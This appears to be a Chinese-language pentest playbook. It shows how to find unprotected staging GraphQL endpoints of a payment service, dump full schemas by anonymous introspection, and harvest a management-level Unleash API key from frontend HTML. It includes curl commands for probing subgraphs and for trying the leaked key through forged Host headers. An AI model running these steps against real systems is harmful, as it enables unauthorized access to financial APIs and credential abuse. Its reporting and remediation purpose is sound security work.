# GraphQL labs 环境匿名内省 → 全量 schema 泄露（附前端 SERVER_DATA 密钥泄露）

## 适用面
- 目标有生产 GraphQL 服务（常见路径 `/graphql`、`/<module>/web/graphql`），同时存在 labs / staging / dev / qa 对等环境。
- 生产端点把内省关死（统一 `code:45` / "Introspection is not allowed"），但预发环境忘关 —— 这是本类最典型的配置差异。
- **同一预发 host 上通常并排挂多个模块子图**（`/<module>/web/graphql`），每个子图是独立暴露面；只探一个会漏。实测同一 host 的 `companies` 与 `e-checks` 两个子图均匿名可内省。
- 前端 SPA 把构建期配置整块内联进匿名 HTML（`window.SERVER_DATA` / `__ENV` / `__NEXT_DATA__`），同一环境里常同时泄露功能开关服务的内网地址与 API key。

> 前端 SERVER_DATA 泄露 Unleash **frontend token**（只读、靠 Wayback 回溯）的通用打法见 kb 1035；本条讲的是 labs 环境 + **管理级 client token** + GraphQL 内省，两者互补。

## 前置
- 零账号 / 零 Cookie / 零 token。
- 本机挂系统代理 / 代理池时必须 `curl --noproxy '*'`（requests 用 `trust_env=False`），否则代理错误页会造出假 200 —— 本类第一误报源。
- 只做只读内省与 GET，不对生产发 mutation。

## 1) 找对等环境（比猜 DNS 更快的是前端）
```bash
# 候选命名：graphql-<env>.<域> / <env>-graphql.<域> / labs.<域>
# 业务前端同批命名：<app>-labs.<域>
for h in graphql-labs graphql-dev graphql-staging graphql-qa; do
  curl -sS --noproxy '*' "https://dns.google/resolve?name=$h.<域>&type=A" | head -c 300; echo
done
```
前端 HTML/JS 里的 `BASE_URL`、`GRAPHQL_URL`、`API_URL` 往往直接写出 labs gql 主机，优先从那里取。

## 2) 一击判定内省是否开启（30 秒）
```bash
curl -sS --noproxy '*' -D hdr.txt -o intro.json \
  -H 'Content-Type: application/json' \
  -H 'Origin: https://<LABS_WEB_HOST>' \
  --data '{"query":"{__schema{queryType{name} mutationType{name} types{name kind}}}"}' \
  'https://graphql-labs.<域>/companies/web/graphql'
```
判据：
- **开启**：HTTP 200，`data.__schema.queryType.name` 存在，`types` 为数组。
- **关闭**：HTTP 200/400 且 `errors[].extensions.error.__schema.code = 45`（或 "Introspection is not allowed"）→ 换下一个环境/子图。
- **注意**：生产返回内省错误 ≠ 生产没有该接口；接口还在，只是 schema 被遮蔽。

## 3) 同 host 多子图逐个探（与 §4 并列，别只打一个）
联邦 / 模块化网关下，`/<module>/web/graphql` 一模块一路径，鉴权与内省开关**各自独立**。
```bash
H=graphql-labs.<域>
for m in companies e-checks payments cards transfers users; do
  printf '%-12s ' "$m"
  curl -sS --noproxy '*' -o /tmp/r.json -w '%{http_code} %{size_download}\n' \
    -H 'Content-Type: application/json' \
    --data '{"query":"{__schema{queryType{fields{name}}}}"}' \
    "https://$H/$m/web/graphql"
  head -c 120 /tmp/r.json; echo
done
```
判据与 §2 相同。两条实操细节：
- 探测路径时若 GET 返回 404/405，**再 POST 一次**——很多网关只在 POST 上路由，GET 404 是假阴性。
- 拿到 `queryType.fields[].name` 后按业务词（`echeck` / `payment` / `company` / `advance` / `endorse`）反推还有哪些模块没探。

实测规模对比（同一 host，同一天）：

| 子图路径 | 规模 | 业务面 |
|---|---|---|
| `/companies/web/graphql` | 183 类型 / 26 Query / 46 Mutation | 企业网银（批量付款、员工、报表、提现） |
| `/e-checks/web/graphql` | Query 9 / Mutation 4（`server_version=develop`） | 电子支票（模拟/确认/取消/执行、预付额度、背书） |

`e-checks` 子图根字段：
```
Query:    searchEChecks, personInformation, advanceRateTiers, advanceEligibility,
          companyAdvanceLimits, toAdvanceEChecks, toEndorseEChecksPage,
          endorsementContacts, advanceBatchEChecksPage
Mutation: createSimulation, confirmSimulation, cancelSimulation, executeECheckAction
```
这些字段名 + 入参类型（`DocumentInput!`、`EChecksPageInput!`、`DocumentType` 枚举）就是打生产同名子图的参数级测试字典。

## 4) 全量导出并统计契约规模
用标准 IntrospectionQuery（`types{...FullType}` + `FullType`/`InputValue`/`TypeRef` 片段）POST 同端点，落盘 `introspection.json`，再解析：
```bash
# 统计根字段与类型数（示例口径）
python3 - <<'EOF'
import json
s=json.load(open('introspection.json'))['data']['__schema']
print('types', len(s['types']))
q=[t for t in s['types'] if t['name']=='Query'][0]
m=[t for t in s['types'] if t['name']=='Mutation'][0]
print('Query roots', len(q['fields']), 'Mutation roots', len(m['fields']))
for f in m['fields']:
    print('M', f['name'])
EOF
```
本次实测规模：companies **183 类型 / Query 26 根 / Mutation 46 根**；e-checks **9 Query / 4 Mutation**。
敏感 mutation 的完整入参（companies 例：`withdrawFundsFromInternalAccount`、`createBulkPaymentFromFile`、`bulkUpdateAllEmployeesStatus`、`addCompanyUser`、`generateAccountReport`；e-checks 例：`executeECheckAction`、`confirmSimulation`）就是打生产同名服务的字段级/参数级测试字典。

## 5) 阴性对照：确认只到契约层（决定定级）
拿到 schema 后，对每个根字段发一条**最小合法查询**，看业务面是否也放行：
```bash
curl -sS --noproxy '*' -H 'Content-Type: application/json' \
  --data '{"query":"query($p:DocumentInput!){ personInformation(person:$p){ __typename } }","variables":{"p":{"type":"CUIT","number":"30712345678"}}}' \
  'https://graphql-labs.<域>/e-checks/web/graphql'
```
- 返回 `{"errors":[{"message":"No tenés permiso","extensions":{"error":{"code":111}}}]}` → 鉴权在 resolver 层生效，泄露范围仅契约，按 **info-leak / low** 记，报告里写清「未取得业务数据」。
- 返回真实数据 → 升级为未授权数据访问，应另立条目，不要混进本条。

本例 e-checks 子图 9 个 Query 与 4 个 Mutation 匿名全部回 `code:111`；`DocumentType` 枚举值逐个试过亦同。

## 6) 生产对照（写报告必做）
同一内省请求打生产同名端点：
```bash
curl -sS --noproxy '*' -H 'Content-Type: application/json' \
  --data '{"query":"{__schema{queryType{name}}}"}' \
  'https://graphql.<域>/companies/web/graphql'
# → {"errors":[{"path":["__schema"],"extensions":{"error":{"__schema":{"code":45}}}}]}
```
结论写法：生产有统一错误出口，labs 保留默认内省 → **环境配置差异导致的 schema 全量泄露**，不是产品本身无防护。同一份报告里要点名「生产同名子图是否也关闭了内省」作为待确认项（本条的 e-checks 子图未在生产侧验证）。

## 7) 同源前端 SERVER_DATA（同一环境配置疏漏的另一面）
```bash
curl -sS --noproxy '*' -A 'Mozilla/5.0' https://<LABS_WEB_HOST>/ -o page.html
grep -o 'SERVER_DATA[^<]\{0,2000\}' page.html
# bundle 复核（本例 /static/js/main.<hash>.js → 200 / 4.4MB，匿名可下）
grep -oE 'src="[^"]+main\.[a-z0-9]+\.js"' page.html
```
关键字段：`BASE_URL`、`GRAPHQL*`、`UNLEASH_URL`、`UNLEASH_API_KEY`、`UNLEASH_ENVIRONMENT`、`AMPLITUDE*`、`FARO*`、`RECAPTCHA*`。
token 形态 `<scope>:<environment>.<64hex>`；`scope=*` 表示全项目。本例拿到的是 **development 环境的全项目 API key**（管理级 client token，可读写 flag，区别于只读的 frontend token），并同时得到内网 AKS 开关服务地址。

## 8) 验证 Unleash key 是否可用（有回显才算）
```bash
# 先解析（内部域通常 NXDOMAIN）
dig +short <UNLEASH_HOST> A
curl -sS --noproxy '*' "https://dns.google/resolve?name=<UNLEASH_HOST>&type=A"
# 若解析到前置/源站 IP，用 --resolve 或伪造 Host 各打一次
curl -sk --noproxy '*' --resolve <UNLEASH_HOST>:443:<IP> "https://<UNLEASH_HOST>/api/client/features" -H "Authorization: <KEY>"
curl -sk --noproxy '*' -H "Host: <UNLEASH_HOST>" "https://<GATEWAY_OR_ORIGIN_IP>/api/client/features" -H "Authorization: <KEY>"
```
判定：
- 200 且返回 `toggles` / 项目列表 → 泄露可直接转化为开关读取，严重度提为 high。
- NXDOMAIN / 网关 404 / 超时 → 只能证明泄露与内网拓扑，按 medium 如实记录。本例 `*.aks` 内网域公网 NXDOMAIN，Host 头打应用网关与源站均 404 —— 该 key 的价值在于拿到 VPN/横向落点之后。

## 9) 失败常见原因
- 未加 `--noproxy '*'` → 代理页假 200/假 404（最常见误判）。
- 打的是生产端点（生产已关内省），没找到 labs。
- **只探了 `/companies` 一个子图**，没枚举 `/e-checks` 等同 host 模块路径；或用 GET 探路径吃到 404 就放弃（先重试 POST）。
- WAF / GraphQL 网关按 Origin 拦：补 `Origin: https://<LABS_WEB_HOST>`，正常头即可，不要加攻击性指纹头。
- 内网域无公网委派（`.aks`/`.internal`/`.ad`）→ key 无法在线验证，别把方向写成已打通。
- key 已被轮换（泄露事实仍成立，需记录时间窗与快照）。

## 10) 处置建议
1. 所有非生产环境关闭 introspection，或仅限管理网段；**逐个子图**关，别只关主网关。
2. 构建期不要把 `UNLEASH_API_KEY` / 分析埋点 key 内联进前端，改由服务端按需下发。
3. 已泄露的 key 立即轮换，并把 scope 从 `*` 收紧到单项目/单环境。
4. labs/预发环境不要复用生产凭证体系与内网服务地址。
5. 生产侧确认同名子图（尤其 e-checks 这类资金/预付链）同样关闭内省。